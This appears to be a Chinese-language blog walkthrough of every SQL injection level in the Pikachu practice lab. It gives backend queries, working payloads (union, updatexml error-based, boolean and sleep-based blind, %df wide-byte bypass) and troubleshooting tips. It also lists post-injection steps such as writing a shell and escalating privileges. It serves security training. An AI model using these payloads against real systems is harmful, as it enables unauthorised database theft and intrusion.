---
title: "Pikachu靶场SQL注入全关卡通关笔记"
date: 2026-11-29
slug: pikachu-sqli-full-walkthrough
description: "覆盖 Pikachu 靶场全部 10 个 SQL 注入关卡：数字型、字符型、搜索型、XX型、增删改注入、HTTP 头注入、布尔/时间盲注、宽字节注入，含原理、Payload 与踩坑记录。"
categories:
    - 网络安全
tags:
    - SQL注入
    - Pikachu
    - Web安全
    - 渗透测试
image: cover.png
---

SQL 注入是 Web 安全最经典的漏洞类型之一，核心成因是代码将用户输入直接拼接到 SQL 语句中执行，导致攻击者可以篡改查询逻辑、窃取数据库数据。本文完整梳理 Pikachu 靶场 SQL-Inject 模块的 10 个关卡，按「回显类 → 操作类 → 头部类 → 盲注类 → 绕过类」的顺序拆解原理、给出标准 Payload、标注踩坑点。为避免图片重复堆砌，每类注入只保留一张代表性截图。

<!--more-->

## 一、基础回显类注入（联合查询）

这类注入的共同特点是：页面会直接返回查询结果，可通过 `union select` 直接拼接查询语句，一次性拖出数据库数据，是最基础、最直观的注入类型。数字型、字符型、搜索型、XX 型四关的差别只在闭合方式，思路完全一致，下文以数字型为例展开。

### 1.1 数字型注入（POST）

#### 漏洞原理
后端直接将用户输入的数字拼接到 SQL 语句中，没有单引号包裹，也没有类型校验，属于最简单的注入场景。

#### 后端 SQL 结构
```sql
select id, email from member where id=$id;
```

#### 通关 Payload
POST 参数 `id` 提交：
```text
1 order by 2#
```
确认字段数为 2 后，使用联合查询：
```text
-1 union select database(), version()#
```

<!-- 截图位置：数字型注入 union 查询回显（本类唯一配图） -->
![数字型注入联合查询效果](images/sql-post-numeric.png)

#### 注意事项
- 数字型注入不需要闭合单引号，直接在数字后拼接语句即可
- `id=-1` 是为了让前半段查询结果为空，确保 union 拼接的结果正常显示
- 本关为 POST 提交，可在输入框直接输入，`#` 无需编码

---

### 1.2 字符型注入（GET）

#### 漏洞原理
用户输入被单引号包裹，需要先闭合单引号，跳出字符串边界，再拼接注入语句。

#### 后端 SQL 结构
```sql
select username, email from member where username='$name';
```

#### 通关 Payload
GET 参数 `name` 提交：
```text
kobe' order by 2#
```
联合查询拖库：
```text
kobe' union select 1, group_concat(table_name) from information_schema.tables where table_schema=database()#
```

#### 注意事项
- 输入框内直接写 `#` 即可；若在地址栏修改，`#` 必须编码为 `%23`，否则会被浏览器当作锚点
- 必须保证前后单引号闭合，否则会触发 SQL 语法错误

---

### 1.3 搜索型注入

#### 漏洞原理
搜索功能通常使用 `like` 模糊查询，用户输入被拼接到 `%'$name'%` 中，注入时需要闭合单引号和百分号。

#### 后端 SQL 结构
```sql
select username, email from member where username like '%$name%';
```

#### 通关 Payload
搜索框提交：
```text
kobe%' and 1=1 #
```
联合查询：
```text
kobe%' union select 1, database() #
```

#### 注意事项
- 注入点前后都有 `%` 和单引号，闭合时要注意语法完整
- 也可以用 `-- -` 替代 `#` 注释尾部语句

---

### 1.4 XX型注入

#### 漏洞原理
属于字符型注入的变种，用户输入被多层括号/特殊符号包裹，需要根据报错信息判断闭合方式，本质仍是单引号闭合。

#### 后端 SQL 结构
通常为 `('$name')` 这类带括号的包裹形式。

#### 通关 Payload
```text
kobe') and 1=1#
```
联合查询：
```text
kobe') union select 1, database()#
```

#### 注意事项
- 闭合方式不固定，核心思路是通过单引号触发报错，根据报错信息反推包裹结构
- 常见包裹形式：`'$name'`、`("$name")`、`('$name')` 等

## 二、数据操作类注入（报错注入）

这类注入发生在 `insert`、`update`、`delete` 等数据操作语句中，没有查询结果回显，通常利用 `updatexml()`、`extractvalue()` 等函数触发报错，将查询结果嵌在错误信息中返回。insert/update 与 delete 手法一致，只保留 insert 的截图。

### 2.1 insert/update 注入

#### 漏洞原理
注册/修改信息时，后端将用户输入拼接到 INSERT 或 UPDATE 语句中，可通过单引号闭合，拼接报错函数获取数据。

#### 后端 SQL 结构
```sql
insert into member(username, pw, sex, phonenum, address, email) 
values('$username','$pw','$sex','$phonenum','$address','$email');
```

#### 通关 Payload
在用户名输入框提交：
```text
test' and updatexml(1,concat(0x7e,database(),0x7e),1) and '
```

<!-- 截图位置：insert 注入报错回显（本类唯一配图） -->
![insert注入报错效果](images/sql-insert-update.png)

#### 注意事项
- INSERT/UPDATE 语句不能用 union 查询，优先使用报错注入
- 前后都要闭合单引号，保证 VALUES 括号内语法完整
- `updatexml()` 单次最多返回 32 位字符，长数据需用 `substr()` 分段读取

---

### 2.2 delete 注入

#### 漏洞原理
删除操作的 id 参数拼接到 DELETE 语句中，同样可通过报错注入获取数据。

#### 后端 SQL 结构
```sql
delete from message where id=$id;
```

#### 通关 Payload
```text
1 or updatexml(1,concat(0x7e,database(),0x7e),1)
```

#### 注意事项
- DELETE 语句是数字型，不需要单引号闭合，直接用 `or` 连接报错函数
- 操作时注意不要误删全部数据，测试后可手动恢复靶场数据

## 三、HTTP 请求头注入

### 3.1 HTTP Header 注入

#### 漏洞原理
后端会将 `User-Agent`、`Accept`、客户端 IP 等请求头信息写入访问日志，这些头信息直接拼接到 INSERT 语句中，零过滤零转义，注入点非常隐蔽。

#### 后端 SQL 结构
```sql
insert into httpinfo(userid, ipaddress, useragent, httpaccept, remoteport) 
values('$userid','$ip','$useragent','$httpaccept','$port');
```

#### 通关 Payload
修改请求头中的 `User-Agent` 为：
```text
' or updatexml(1,concat(0x7e,database(),0x7e),1) or '
```

也可修改 `Accept` 头，Payload 格式完全通用。

<!-- 截图位置：HTTP Header 注入报错回显 -->
![HTTP头注入报错效果](images/sql-http-header.png)

#### 注意事项
- 浏览器 JS 无法修改 `User-Agent`（属于禁止修改头），需通过 Burp Suite 抓包、curl 命令或浏览器开发者工具「编辑并重发」功能修改
- 本关需要先登录才能访问，默认账号 `admin/123456`
- `and` 可能因短路导致报错函数不执行，推荐使用 `or` 连接

## 四、无回显盲注类

这类注入没有任何数据回显，也没有报错信息，只能通过页面状态或响应时间判断 SQL 条件的真假，逐位猜测数据库内容。

### 4.1 布尔盲注（base on boolean）

#### 漏洞原理
页面只有两种状态：查询命中返回用户信息，未命中提示「用户名不存在」。利用这 1 bit 的信息，通过二分法逐位猜解数据。

#### 后端 SQL 结构
```sql
select username, email from member where username='$name';
```

#### 基准验证
| Payload | 页面现象 | 说明 |
| --- | --- | --- |
| `kobe` | 返回 uid=3 | 正常基准 |
| `kobe' and 1=1#` | 返回 uid=3 | 条件恒真，注入生效 |
| `kobe' and 1=2#` | 提示不存在 | 条件恒假 |

#### 二分法猜解模板
测库名长度：
```sql
kobe' and length(database())=7#
```
逐位猜字符：
```sql
kobe' and ascii(substr(database(),1,1))>100#
```

<!-- 截图位置：布尔盲注恒真条件下的回显（真假两态只放一张） -->
![布尔盲注恒真验证](images/sql-boolean-true.png)

#### 注意事项
- 必须以真实存在的用户名（如 `kobe`）为基准，否则 `and` 左侧恒假，无法判断条件
- 手工测 2~3 位理解原理即可，完整脱库建议用 Python 脚本或 sqlmap 自动化

---

### 4.2 时间盲注（base on time）

#### 漏洞原理
页面连「命中/未命中」的状态差异都没有，返回内容完全一致。通过 `sleep()` 函数制造响应延迟，用「是否延迟」作为判断信号。

#### 后端 SQL 结构
```sql
select username, email from member where username='$name';
```
查询无论是否命中，页面输出完全相同。

#### 基准验证
| Payload | 现象 | 说明 |
| --- | --- | --- |
| `kobe` | 瞬间返回 | 正常基准 |
| `kobe' and if(1=1,sleep(3),0)#` | 延迟约 3 秒 | 条件恒真，触发睡眠 |
| `kobe' and if(1=2,sleep(3),0)#` | 瞬间返回 | 条件恒假 |

#### 猜解模板
测库名长度：
```sql
kobe' and if(length(database())=7,sleep(3),0)#
```
逐位猜字符：
```sql
kobe' and if(ascii(substr(database(),1,1))>100,sleep(3),0)#
```

> 本关页面无任何视觉差异，截图无法体现"延迟"，故不配图，以响应耗时（约 3.1 秒）作为判断依据。

#### 注意事项
- 睡眠时间建议设 3 秒以上，避免网络波动导致误判
- 速度远慢于布尔盲注，完整脱库必须依赖自动化脚本
- 大量慢查询在数据库审计中特征明显，容易触发告警

## 五、编码绕过类注入

### 5.1 宽字节注入

#### 漏洞原理
后端对单引号做转义处理（`'` → `\'`），但数据库连接编码为 GBK。在单引号前添加 `%df`，转义后形成 `%df%5c%27`，其中 `%df%5c` 会被 GBK 识别为一个汉字，反斜杠被「吃掉」，单引号成功逃逸。

成立条件：转义编码与解析编码不一致（转义按 UTF-8，解析按 GBK）。

#### 后端 SQL 结构
```sql
select id, email from member where username='$name';
```
输入先经过转义函数处理，再执行查询。

#### 通关 Payload
```text
kobe%df' union select 1, database()#
```

<!-- 截图位置：宽字节绕过成功后的回显（失败对照用文字说明即可） -->
![宽字节注入成功效果](images/sql-widebyte-success.png)

#### 注意事项
- 浏览器输入框会将 `%` 二次编码，需通过 Burp 改包或 curl 命令发送真实字节
- 验证时使用 `or` 逻辑，避免 `and` 因用户名不存在导致恒假，误判为注入失败；不加 `%df` 时单引号被转义，页面提示用户名不存在，可作为失败对照
- 本关无报错回显，报错注入失效，只能用 union 查询拖数据
- 现代系统普遍使用 UTF-8 编码，宽字节漏洞多出现在老旧 GBK 站点中

## 六、通用方法论与工具

### 6.1 注入判断流程
1.  **找注入点**：输入单引号，观察是否报错、页面是否异常
2.  **判类型**：数字型/字符型；有回显/有报错/无回显
3.  **选手段**：有回显用联合查询，有报错用报错注入，有状态差用布尔盲注，全无差异用时间盲注
4.  **脱数据**：先库名 → 再表名 → 再字段名 → 最后拖核心数据
5.  **提权限**：条件允许时读文件、写 shell、提权

### 6.2 优先级排序
联合查询注入 > 报错注入 > 布尔盲注 > 时间盲注
越靠前速度越快、利用越简单；越靠后越隐蔽、速度越慢。

### 6.3 常用工具
- **Burp Suite**：抓包改包、重放请求、Intruder 自动化猜解
- **sqlmap**：业内标配注入工具，自动识别类型、批量脱库
- **Python 脚本**：自定义二分逻辑，适配特殊场景

## 七、全关卡踩坑汇总

| 序号 | 现象 | 真实原因 | 解决方案 |
| --- | --- | --- | --- |
| 1 | 地址栏写 `#` 注入失效 | `#` 被浏览器当作锚点，后端收不到 | 替换为 URL 编码 `%23` |
| 2 | 输入框写 `%23` 无效 | 输入框内 `%` 会被二次编码 | 输入框直接写 `#`，地址栏才用 `%23` |
| 3 | `and 1=1` 无返回结果 | 左侧查询结果为空，`and` 短路 | 改用 `or` 或确保基准查询有结果 |
| 4 | 宽字节输入框提交无效 | `%df` 被编码为 `%25df`，非真实字节 | Burp 改包 / curl 直发真实字节 |
| 5 | 宽字节 `and` 验证失败 | 用户名拼接汉字后不存在，非漏洞失效 | 改用 `or` 逻辑验证 |
| 6 | HTTP 头注入 JS 修改无效 | `User-Agent` 属于浏览器禁止修改头 | 用开发者工具「编辑并重发」或抓包工具 |
| 7 | 盲注结果判断不准 | 网络波动、服务器负载导致误差 | 延长睡眠时间、多次请求验证 |
| 8 | `updatexml` 数据显示不全 | 函数单次最多返回 32 字符 | 用 `substr()` 分段读取 |
